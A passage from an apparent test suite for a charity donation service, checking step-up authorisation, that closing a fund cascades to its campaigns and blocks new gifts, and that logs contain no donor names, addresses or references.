    expect(await codeOf(decide('rev', 'fund', fixture.zakat))).toEqual([403, 'step_up_required']);
    h.setNow(START);
  });

  it('closes a fund at once, and with it everything that gives to it', async () => {
    const told = await changes(IDS.a1);
    const closed = await post('tre', `/funds/${fixture.general}/closure`);
    expect(closed.json).toMatchObject({ closedAt: START.toISOString() });
    expect(await changes(IDS.a1)).toBe(told + 1);
    // The zakat fund lets the general fund carry its fees, so nobody would pay them now.
    expect((await open('/giving')).json.campaigns).toEqual([]);
    expect(
      await codeOf(
        open('/gifts', { campaignId: fixture.campaign, pence: 500, language: 'en', giftAid: null }),
      ),
    ).toEqual([409, 'campaign_closed']);
  });

  it('writes no name, reference or address in its logs', () => {
    const text = h.logs.join('\n');
    expect(text.length).toBeGreaterThan(1000);
    expect(text).not.toMatch(/Sentinel|Hidden Lane|ZZ1|Payername|payer-secret|cs_test_/);
  });
});
